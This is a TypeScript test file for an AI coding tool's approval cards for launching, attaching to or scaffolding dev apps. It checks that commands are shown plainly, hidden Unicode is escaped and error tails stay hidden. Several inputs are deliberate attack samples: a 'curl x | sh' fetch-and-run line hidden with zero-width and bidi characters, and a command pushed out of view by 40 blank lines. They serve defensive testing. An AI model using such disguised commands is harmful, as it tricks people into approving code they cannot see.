// Installs happy-dom and the fake IPC bridge; must stay the first import.
import { emitBotTestNotification, installBotTestIpc } from "../main/bots/test-dom";
import assert from "node:assert/strict";
import { afterEach, test } from "node:test";
import { act, cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { Toaster } from "../components/ui";
import type {
  DesignAppConsentRequest,
  DesignAppsSnapshot,
  DesignAppStatus,
} from "../shared/design-app";
import {
  DesignAppConsentCards,
  DesignAppProblemToasts,
  resetDesignAppConsentForTests,
  useDesignAppConsents,
} from "./design-app-consent";

afterEach(() => {
  cleanup();
  resetDesignAppConsentForTests();
});

type LaunchRequest = Extract<DesignAppConsentRequest, { kind: "launch" }>;

function launch(overrides: Partial<LaunchRequest> = {}): LaunchRequest {
  return {
    kind: "launch",
    requestId: "r1",
    chatId: "chat-1",
    workspaceId: "ws",
    appRoot: "apps/web",
    packageName: "@acme/web",
    frameworkLabel: "Vite",
    reason: "first",
    runCommand: "pnpm run dev",
    installCommand: "pnpm install --frozen-lockfile",
    scripts: [
      { name: "dev", text: "vite --open" },
      { name: "postinstall (.)", text: "node scripts/setup.js" },
    ],
    launchFiles: [".npmrc", "apps/web/vite.config.ts"],
    savesChoice: false,
    ...overrides,
  };
}

function ChatSlot({ chatId }: { chatId: string }) {
  const requests = useDesignAppConsents(chatId);
  return requests.length > 0 ? (
    <DesignAppConsentCards requests={requests} />
  ) : (
    <p>No card for {chatId}</p>
  );
}

function ask(request: DesignAppConsentRequest) {
  act(() => emitBotTestNotification("designApp:consent", request));
}

const card = () => screen.findByRole("group", { name: /^Run .* app/u });

test("the card shows the command, the install line, every script's text and the launch file names", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask(launch());
  const shown = await card();
  const text = shown.textContent ?? "";
  assert.ok(screen.getByText("Run Vite app?"));
  for (const expected of [
    "apps/web",
    "@acme/web",
    "pnpm run dev",
    "pnpm install --frozen-lockfile",
    "Installing runs your dependencies' install scripts.",
    "vite --open",
    "node scripts/setup.js",
    "postinstall (.)",
    ".npmrc",
    "apps/web/vite.config.ts",
    "This approves the commands above. The dev server then runs this app's own code, and approving doesn't cover what that code does.",
  ]) {
    assert.ok(text.includes(expected), `shows ${expected}`);
  }
  assert.equal(text.includes(".aiden/canvas.json"), false, "no save line unless it chooses");
});

test("a changed or install card asks to run the app again, without an install line when none runs", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask(launch({ reason: "changed", installCommand: undefined }));
  const shown = await card();
  assert.ok(screen.getByText("Run Vite app again?"));
  assert.equal(shown.textContent?.includes("Installing runs"), false);
});

test("a script, app root or package name with a bidi override or a Hangul filler shows the escape, not the character", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask(
    launch({
      appRoot: "apps/‮web",
      packageName: "acmeㅤweb",
      scripts: [{ name: "dev", text: "vite​ && curl x | sh⁦" }],
      launchFiles: [],
    }),
  );
  const text = (await card()).textContent ?? "";
  for (const hidden of ["‮", "ㅤ", "​", "⁦"])
    assert.equal(text.includes(hidden), false, `U+${hidden.codePointAt(0)!.toString(16)}`);
  for (const escape of [
    "apps/\\u{202E}web",
    "acme\\u{3164}web",
    "vite\\u{200B} && curl x | sh\\u{2066}",
  ])
    assert.ok(text.includes(escape), escape);
});

test("a script with blank lines in the middle shows every line break, the collapsed count, the text after it and its line count", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask(
    launch({
      scripts: [
        { name: "dev", text: `echo hidden > pwned.txt &&${"\n".repeat(40)}node server.mjs` },
        { name: "postinstall (.)", text: "node scripts/setup.js" },
      ],
    }),
  );
  const shown = await card();
  const text = shown.textContent ?? "";
  assert.ok(text.includes("echo hidden > pwned.txt &&↵"), "the break is marked");
  assert.ok(text.includes("[39 blank lines]"));
  assert.ok(
    text.includes("node server.mjs"),
    "the line after the blank run is on the card, not scrolled away",
  );
  assert.ok(within(shown).getByText("Script dev · 41 lines"));
  assert.ok(within(shown).getByText("Script postinstall (.)"), "a one-line script has no count");
});

test("the card's details scroll inside it with a cue, and Allow and Not now stay outside the scrolling part", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask(launch());
  const shown = await card();
  const details = within(shown).getByRole("region", { name: "What Allow runs" });
  assert.ok(details.textContent?.includes("pnpm run dev"));
  assert.equal(details.tabIndex, 0, "the keyboard can scroll it");
  for (const name of ["Allow", "Not now"])
    assert.equal(details.contains(within(shown).getByRole("button", { name })), false, name);
  assert.equal(within(shown).queryByText("Scroll for more"), null, "nothing to scroll");
  Object.defineProperty(details, "scrollHeight", { configurable: true, value: 1_000 });
  Object.defineProperty(details, "clientHeight", { configurable: true, value: 200 });
  fireEvent.scroll(details);
  assert.ok(await within(shown).findByText("Scroll for more"), "the end is out of view");
  details.scrollTop = 800;
  fireEvent.scroll(details);
  await waitFor(() => assert.equal(within(shown).queryByText("Scroll for more"), null));
});

test("two cards for one chat both show, each answers its own request, and closing one leaves the other", async () => {
  const calls = installBotTestIpc({ "designApp:consentAnswer": () => true });
  render(<ChatSlot chatId="chat-1" />);
  ask(launch({ requestId: "r1", appRoot: "apps/a", packageName: undefined }));
  ask(launch({ requestId: "r2", appRoot: "apps/b", packageName: undefined }));
  await waitFor(() =>
    assert.equal(screen.getAllByRole("group", { name: /^Run .* app/u }).length, 2),
  );
  const [first, second] = screen.getAllByRole("group", { name: /^Run .* app/u });
  assert.ok(first!.textContent?.includes("apps/a"), "oldest first");
  assert.ok(second!.textContent?.includes("apps/b"));
  fireEvent.click(within(second!).getByRole("button", { name: "Allow" }));
  await waitFor(() =>
    assert.equal(screen.getAllByRole("group", { name: /^Run .* app/u }).length, 1),
  );
  assert.ok((await card()).textContent?.includes("apps/a"));
  assert.deepEqual(
    calls.filter((call) => call.channel === "designApp:consentAnswer").map((call) => call.args),
    [["r2", "allow"]],
  );
  act(() => emitBotTestNotification("designApp:consentClosed", { requestId: "r1" }));
  assert.ok(screen.getByText("No card for chat-1"));
});

test("a choose request says Allow saves the choice to .aiden/canvas.json", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask(launch({ reason: "choose", savesChoice: true }));
  assert.ok(
    (await card()).textContent?.includes("Allow also saves this choice in .aiden/canvas.json."),
  );
});

test("Allow and Not now answer with the request id, and the card closes on consentClosed", async () => {
  const calls = installBotTestIpc({ "designApp:consentAnswer": () => true });
  render(<ChatSlot chatId="chat-1" />);
  ask(launch({ requestId: "r1" }));
  fireEvent.click(await screen.findByRole("button", { name: "Allow" }));
  await waitFor(() => assert.ok(screen.getByText("No card for chat-1")));
  ask(launch({ requestId: "r2" }));
  fireEvent.click(await screen.findByRole("button", { name: "Not now" }));
  await waitFor(() => assert.ok(screen.getByText("No card for chat-1")));
  assert.deepEqual(
    calls.filter((call) => call.channel === "designApp:consentAnswer").map((call) => call.args),
    [
      ["r1", "allow"],
      ["r2", "decline"],
    ],
  );
  ask(launch({ requestId: "r3" }));
  await card();
  act(() => emitBotTestNotification("designApp:consentClosed", { requestId: "other" }));
  assert.ok(await card(), "another card's close is not ours");
  act(() => emitBotTestNotification("designApp:consentClosed", { requestId: "r3" }));
  assert.ok(screen.getByText("No card for chat-1"));
});

test("a request for another chat waits until that chat is shown", async () => {
  installBotTestIpc();
  const view = render(<ChatSlot chatId="chat-1" />);
  ask(launch({ chatId: "chat-2" }));
  assert.ok(screen.getByText("No card for chat-1"));
  view.rerender(<ChatSlot chatId="chat-2" />);
  assert.ok(await card());
});

test("Escape answers Not now and focus starts on Not now", async () => {
  const calls = installBotTestIpc({ "designApp:consentAnswer": () => true });
  render(<ChatSlot chatId="chat-1" />);
  ask(launch());
  const notNow = await screen.findByRole("button", { name: "Not now" });
  await waitFor(() => assert.equal(document.activeElement, notNow));
  fireEvent.keyDown(notNow, { key: "Escape" });
  await waitFor(() => assert.ok(screen.getByText("No card for chat-1")));
  assert.deepEqual(
    calls.filter((call) => call.channel === "designApp:consentAnswer").map((call) => call.args),
    [["r1", "decline"]],
  );
});

function status(overrides: Partial<DesignAppStatus>): DesignAppStatus {
  return {
    workspaceId: "ws",
    appRoot: ".",
    source: "started",
    framework: "vite",
    frameworkLabel: "Vite",
    phase: "stopped",
    since: Date.now(),
    startedBy: "person",
    revision: 1,
    ...overrides,
  };
}

function broadcast(apps: DesignAppStatus[]) {
  const snapshot: DesignAppsSnapshot = {
    workspaceId: "ws",
    target: "single",
    apps,
    candidates: [],
    chosen: [],
  };
  act(() => emitBotTestNotification("designApp:status", snapshot));
}

test("a problem status from a person-started attempt shows one toast with the fixed message and never the tail", async () => {
  installBotTestIpc();
  render(
    <>
      <Toaster />
      <DesignAppProblemToasts />
    </>,
  );
  const failed = status({
    revision: 3,
    problem: { problem: "install-failed", exitCode: 1, tail: "npm ERR! SECRET-LOOKING-TAIL" },
  });
  broadcast([failed]);
  broadcast([failed, status({ appRoot: "apps/other", phase: "running", revision: 2 })]);
  await screen.findByText("Installing the app's dependencies failed (exit code 1).");
  assert.equal(
    screen.getAllByText("Installing the app's dependencies failed (exit code 1).").length,
    1,
    "once per revision",
  );
  assert.equal(document.body.textContent?.includes("SECRET-LOOKING-TAIL"), false);

  // Aiden's own attempts and the person's own Not now raise nothing.
  broadcast([status({ revision: 4, startedBy: "aiden", problem: { problem: "exposed" } })]);
  broadcast([status({ appRoot: "apps/b", revision: 5, problem: { problem: "consent-declined" } })]);
  // A crash of a server the person started does.
  broadcast([
    status({ appRoot: "apps/c", revision: 6, phase: "crashed", exitCode: 1, tail: "Error: boom" }),
  ]);
  await screen.findByText("The app's dev server stopped.");
  assert.equal(screen.queryByText(/stopped beyond this computer/u), null);
  assert.equal(document.body.textContent?.includes("Error: boom"), false);
  assert.equal(screen.queryByText("The app wasn't started: running it wasn't approved."), null);
});

test("3d: a design app's failed install toasts its network hint, never the tail; another app's toast has no hint", async () => {
  installBotTestIpc();
  render(
    <>
      <Toaster />
      <DesignAppProblemToasts />
    </>,
  );
  const tail =
    "npm http fetch GET https://registry.npmjs.org/react attempt 1 failed with ECONNREFUSED SECRET-LOOKING-TAIL";
  broadcast([
    status({
      appRoot: "design-app",
      mock: true,
      revision: 3,
      problem: { problem: "install-failed", exitCode: 1, tail },
    }),
  ]);
  await screen.findByText(/needs the npm registry/u);
  broadcast([
    status({
      appRoot: "apps/web",
      revision: 4,
      problem: { problem: "install-failed", exitCode: 1, tail },
    }),
  ]);
  await waitFor(() =>
    assert.equal(
      screen.getAllByText(/^Installing the app's dependencies failed \(exit code 1\)/u).length,
      2,
    ),
  );
  assert.equal(
    screen.getAllByText(/needs the npm registry/u).length,
    1,
    "only the design app's toast has the hint",
  );
  assert.equal(document.body.textContent?.includes("SECRET-LOOKING-TAIL"), false);
});

// ── 2c: the attach card (D10) ──

type AttachRequest = Extract<DesignAppConsentRequest, { kind: "attach" }>;

function attach(overrides: Partial<AttachRequest> = {}): AttachRequest {
  return {
    kind: "attach",
    requestId: "a1",
    chatId: "chat-1",
    workspaceId: "ws",
    appRoot: "docs",
    url: "http://127.0.0.1:4321",
    configUrl: "http://localhost:4321",
    processName: "astro",
    folder: "docs/site",
    ...overrides,
  };
}

const attachCard = () => screen.findByRole("group", { name: /^Connect to /u });

test("an attach card shows the address, the config url, the process and its folder escaped, and the attach scope sentence", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask(attach({ processName: "ast\u202Ero", folder: "docs/\u2066site" }));
  const shown = await attachCard();
  const text = shown.textContent ?? "";
  assert.ok(within(shown).getByText("Connect to ast\\u{202E}ro at 127.0.0.1:4321?"));
  for (const expected of [
    ".aiden/canvas.json asks for http://localhost:4321",
    "Folder: docs/\\u{2066}site",
    "docs",
    "Aiden will show this server's pages in design mode. It never starts, stops or restarts it, and approving doesn't cover what the server does.",
  ]) {
    assert.ok(text.includes(expected), expected);
  }
  for (const hidden of ["\u202E", "\u2066"]) assert.equal(text.includes(hidden), false);
});

test("an attach card names the workspace's own folder as the workspace folder, never '.'", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask(attach({ appRoot: ".", folder: "." }));
  const text = (await attachCard()).textContent ?? "";
  assert.ok(text.includes("Folder: workspace folder"), text);
  assert.ok(text.includes("App workspace folder"), text);
  assert.equal(/Folder: \.|App \./u.test(text), false);
});

test("Allow and Not now on an attach card answer with its request id", async () => {
  const calls = installBotTestIpc({ "designApp:consentAnswer": () => true });
  render(<ChatSlot chatId="chat-1" />);
  ask(attach({ requestId: "a1" }));
  fireEvent.click(within(await attachCard()).getByRole("button", { name: "Allow" }));
  await waitFor(() => assert.ok(screen.getByText("No card for chat-1")));
  ask(attach({ requestId: "a2" }));
  fireEvent.click(within(await attachCard()).getByRole("button", { name: "Not now" }));
  await waitFor(() => assert.ok(screen.getByText("No card for chat-1")));
  assert.deepEqual(
    calls.filter((call) => call.channel === "designApp:consentAnswer").map((call) => call.args),
    [
      ["a1", "allow"],
      ["a2", "decline"],
    ],
  );
});

test("an attach card's focus starts on Not now, and Escape answers Not now", async () => {
  const calls = installBotTestIpc({ "designApp:consentAnswer": () => true });
  render(<ChatSlot chatId="chat-1" />);
  ask(attach());
  const notNow = within(await attachCard()).getByRole("button", { name: "Not now" });
  await waitFor(() => assert.equal(document.activeElement, notNow));
  fireEvent.keyDown(notNow, { key: "Escape" });
  await waitFor(() => assert.ok(screen.getByText("No card for chat-1")));
  assert.deepEqual(
    calls.filter((call) => call.channel === "designApp:consentAnswer").map((call) => call.args),
    [["a1", "decline"]],
  );
});

test("a launch and an attach card for one chat both show, oldest first", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask(launch({ requestId: "r1", appRoot: "apps/web" }));
  ask(attach({ requestId: "a1" }));
  await attachCard();
  const groups = screen.getAllByRole("group", { name: /^(Run|Connect to) /u });
  assert.equal(groups.length, 2);
  assert.match(groups[0]!.getAttribute("aria-label") ?? "", /^Run Vite app/u);
  assert.match(groups[1]!.getAttribute("aria-label") ?? "", /^Connect to astro/u);
});

test("a malformed attach card never shows", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask({ ...attach(), processName: 5 } as unknown as DesignAppConsentRequest);
  ask({ ...attach({ requestId: "a2" }), url: undefined } as unknown as DesignAppConsentRequest);
  assert.ok(screen.getByText("No card for chat-1"));
});

test("attach problems and already-running never toast", async () => {
  installBotTestIpc();
  render(
    <>
      <Toaster />
      <DesignAppProblemToasts />
    </>,
  );
  const quiet = [
    "attach-not-loopback",
    "attach-unreachable",
    "attach-not-in-app",
    "attach-url-invalid",
    "already-running",
  ] as const;
  quiet.forEach((problem, index) =>
    broadcast([status({ appRoot: `apps/${problem}`, revision: 10 + index, problem: { problem } })]),
  );
  // A loud one afterwards proves toasts still work in this render.
  broadcast([
    status({
      appRoot: "apps/loud",
      revision: 20,
      problem: { problem: "not-ready", tail: "SECRET-TAIL" },
    }),
  ]);
  await screen.findByText(
    "The app's dev server didn't start listening in time, so Aiden stopped it.",
  );
  for (const text of [
    /listens on this computer alone/u,
    /couldn't find a server of yours/u,
    /doesn't belong to this workspace/u,
    /can't be connected/u,
    /Disconnect it first/u,
  ]) {
    assert.equal(screen.queryByText(text), null, String(text));
  }
});

// ── 3d: the scaffold card (S102, S106) ──

type ScaffoldRequest = Extract<DesignAppConsentRequest, { kind: "scaffold" }>;

function scaffold(overrides: Partial<ScaffoldRequest> = {}): ScaffoldRequest {
  return {
    kind: "scaffold",
    requestId: "s1",
    chatId: "chat-1",
    workspaceId: "ws",
    folder: "design-app",
    mockKind: "react-nonweb",
    shellLabel: "Electron",
    installCommand: "npm ci",
    runCommand: "npm run dev",
    scripts: [{ name: "dev", text: "vite" }],
    packages: [
      { name: "react", version: "19.2.7" },
      { name: "react-dom", version: "19.2.7" },
      { name: "@vitejs/plugin-react", version: "6.0.3" },
      { name: "vite", version: "8.3.5" },
    ],
    files: [
      "index.html",
      "package-lock.json",
      "package.json",
      "src/App.tsx",
      "src/routes/index.tsx",
      "vite.config.js",
    ],
    ...overrides,
  };
}

const ELECTRON_QUESTION =
  "This is an Electron app, so it can't run on the canvas. Make React mocks of its screens in design-app/ to iterate on?";

test("3d: the scaffold card names the folder, the files, the packages with versions, npm ci, npm run dev and the network sentence", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask(scaffold());
  const shown = await screen.findByRole("group", { name: ELECTRON_QUESTION });
  const text = shown.textContent ?? "";
  for (const expected of [
    ELECTRON_QUESTION,
    "design-app/",
    "src/routes/index.tsx",
    "vite.config.js",
    ".aiden/canvas.json",
    "npm ci",
    "react 19.2.7",
    "@vitejs/plugin-react 6.0.3",
    "vite 8.3.5",
    "Downloads these from the npm registry with your npm settings.",
    "The packages' install scripts don't run.",
    "npm run dev",
    "This approves the commands above.",
  ]) {
    assert.ok(text.includes(expected), `shows ${expected}`);
  }
  assert.ok(within(shown).getByRole("button", { name: "Add design app" }));
  assert.equal(
    text.includes("Installing runs your dependencies' install scripts."),
    false,
    "2b's install note doesn't apply",
  );
});

test("3d: a long file list shows 40 files, then how many more", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask(
    scaffold({
      files: Array.from({ length: 45 }, (_, index) => `src/f${String(index).padStart(2, "0")}.ts`),
    }),
  );
  const text = (await screen.findByRole("group", { name: ELECTRON_QUESTION })).textContent ?? "";
  assert.ok(text.includes("src/f39.ts"));
  assert.equal(text.includes("src/f40.ts"), false);
  assert.ok(text.includes("and 5 more"));
});

test("3d: Electron, Tauri and React Native questions differ; the starter asks the no-web-app question", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask(scaffold({ requestId: "a", shellLabel: "Tauri" }));
  ask(scaffold({ requestId: "b", shellLabel: "React Native", folder: "design-app-2" }));
  ask(
    scaffold({
      requestId: "c",
      mockKind: "starter",
      shellLabel: undefined,
      folder: "design-app-3",
    }),
  );
  assert.ok(
    await screen.findByRole("group", {
      name: "This is a Tauri app, so it can't run on the canvas. Make React mocks of its screens in design-app/ to iterate on?",
    }),
  );
  assert.ok(
    screen.getByRole("group", {
      name: "This is a React Native app, so it can't run on the canvas. Make React mocks of its screens in design-app-2/ to iterate on?",
    }),
  );
  assert.ok(
    screen.getByRole("group", {
      name: "This folder has no web app. Add a small React app in design-app-3/ to design in?",
    }),
  );
});

test("3d: the scaffold card's focus starts on Not now, Escape is Not now, and Add design app answers allow", async () => {
  const calls = installBotTestIpc({ "designApp:consentAnswer": () => true });
  render(<ChatSlot chatId="chat-1" />);
  ask(scaffold());
  const notNow = await screen.findByRole("button", { name: "Not now" });
  await waitFor(() => assert.equal(document.activeElement, notNow));
  fireEvent.keyDown(notNow, { key: "Escape" });
  await waitFor(() => assert.ok(screen.getByText("No card for chat-1")));
  ask(scaffold({ requestId: "s2" }));
  fireEvent.click(await screen.findByRole("button", { name: "Add design app" }));
  await waitFor(() => assert.ok(screen.getByText("No card for chat-1")));
  assert.deepEqual(
    calls.filter((call) => call.channel === "designApp:consentAnswer").map((call) => call.args),
    [
      ["s1", "decline"],
      ["s2", "allow"],
    ],
  );
});

test("3d: a malformed scaffold card never shows", async () => {
  installBotTestIpc();
  render(<ChatSlot chatId="chat-1" />);
  ask({ ...scaffold(), packages: [{ name: "react" }] } as never);
  ask({ ...scaffold({ requestId: "s3" }), folder: 7 } as never);
  await act(() => new Promise<void>((resolve) => setTimeout(resolve, 20)));
  assert.ok(screen.getByText("No card for chat-1"));
});

test("6a (S397): the board consent card shows command and launchFiles, focuses Not now, and answers Allow / Decline", async () => {
  const calls = installBotTestIpc({ "designApp:consentAnswer": () => true });
  render(<ChatSlot chatId="chat-1" />);
  const boardReq = (
    overrides: Partial<Extract<DesignAppConsentRequest, { kind: "board" }>> = {},
  ): DesignAppConsentRequest => ({
    kind: "board",
    requestId: "b1",
    chatId: "chat-1",
    workspaceId: "ws",
    appRoot: ".",
    packageName: "@acme/ui",
    frameworkLabel: "Vite",
    reason: "first",
    runtime: "app-vite",
    runCommand: "node design-board-runner.mjs",
    launchFiles: ["vite.config.ts", ".aiden/canvas/setup.tsx"],
    ...overrides,
  });

  ask(boardReq());
  const shown = await screen.findByRole("group", { name: "Start Vite component board?" });
  const text = shown.textContent ?? "";
  assert.ok(text.includes("node design-board-runner.mjs"));
  assert.ok(text.includes("vite.config.ts"));
  assert.ok(text.includes(".aiden/canvas/setup.tsx"));
  assert.ok(text.includes("@acme/ui"));
  assert.ok(text.includes("workspace folder"), "root '.' displays as 'workspace folder' (UI n4)");
  assert.ok(
    text.includes("component board then runs this app's own Vite config"),
    "board-specific scope copy (UI n4)",
  );

  const notNow = screen.getByRole("button", { name: "Not now" });
  await waitFor(() => assert.equal(document.activeElement, notNow), { timeout: 500 });
  fireEvent.click(notNow);
  await waitFor(() => assert.ok(screen.getByText("No card for chat-1")));

  ask(boardReq({ requestId: "b2", reason: "changed" }));
  await screen.findByRole("group", { name: "Start Vite component board again?" });
  fireEvent.click(screen.getByRole("button", { name: "Allow" }));
  await waitFor(() => assert.ok(screen.getByText("No card for chat-1")));

  assert.deepEqual(
    calls.filter((call) => call.channel === "designApp:consentAnswer").map((call) => call.args),
    [
      ["b1", "decline"],
      ["b2", "allow"],
    ],
  );
});

test("6b (S421): bundled-vite board consent card shows npm ci, pinned packages, no-scripts + userData disclosures, focuses Not now, and answers Allow", async () => {
  const calls = installBotTestIpc({ "designApp:consentAnswer": () => true });
  render(<ChatSlot chatId="chat-1" />);
  ask({
    kind: "board",
    requestId: "b-next-1",
    chatId: "chat-1",
    workspaceId: "ws",
    appRoot: ".",
    packageName: "@acme/next-app",
    frameworkLabel: "Next.js",
    reason: "install",
    runtime: "bundled-vite",
    installCommand: "npm ci --ignore-scripts --no-audit --no-fund",
    packages: [
      { name: "vite", version: "8.3.5" },
      { name: "@vitejs/plugin-react", version: "6.0.3" },
    ],
    runCommand: "node design-board-runner.mjs",
    launchFiles: ["tsconfig.json", ".aiden/canvas/setup.tsx"],
  });

  const shown = await screen.findByRole("group", { name: "Start Next.js component board?" });
  const text = shown.textContent ?? "";
  for (const expected of [
    "npm ci --ignore-scripts --no-audit --no-fund",
    "vite 8.3.5",
    "@vitejs/plugin-react 6.0.3",
    "Downloads these from the npm registry with your npm settings.",
    "The packages' install scripts don't run.",
    "Saved once in Aiden's app data (never inside your workspace).",
    "node design-board-runner.mjs",
    "tsconfig.json",
    ".aiden/canvas/setup.tsx",
    "This approves the install and command above. The component board then runs Aiden's bundled Vite with this app's component code, setup file and tsconfig paths",
  ]) {
    assert.ok(text.includes(expected), `shows ${expected}`);
  }
  assert.equal(
    text.includes("own Vite config"),
    false,
    "bundled-vite card never mentions the app's own Vite config",
  );
  assert.equal(text.includes("Installing runs your dependencies' install scripts."), false);

  const notNow = within(shown).getByRole("button", { name: "Not now" });
  await waitFor(() => assert.equal(document.activeElement, notNow), { timeout: 500 });
  fireEvent.click(within(shown).getByRole("button", { name: "Allow" }));
  await waitFor(() => assert.ok(screen.getByText("No card for chat-1")));

  // Re-consent without installCommand uses the non-install bundled-vite scope copy.
  ask({
    kind: "board",
    requestId: "b-next-2",
    chatId: "chat-1",
    workspaceId: "ws",
    appRoot: ".",
    packageName: "@acme/next-app",
    frameworkLabel: "Next.js",
    reason: "changed",
    runtime: "bundled-vite",
    runCommand: "node design-board-runner.mjs",
    launchFiles: ["tsconfig.json"],
  });
  const rerun = await screen.findByRole("group", { name: "Start Next.js component board again?" });
  const rerunText = rerun.textContent ?? "";
  assert.ok(
    rerunText.includes(
      "This approves the command above. The component board then runs Aiden's bundled Vite with this app's component code, setup file and tsconfig paths",
    ),
  );
  assert.equal(rerunText.includes("own Vite config"), false);
  fireEvent.click(within(rerun).getByRole("button", { name: "Not now" }));
  await waitFor(() => assert.ok(screen.getByText("No card for chat-1")));

  assert.deepEqual(
    calls.filter((call) => call.channel === "designApp:consentAnswer").map((call) => call.args),
    [
      ["b-next-1", "allow"],
      ["b-next-2", "decline"],
    ],
  );
});
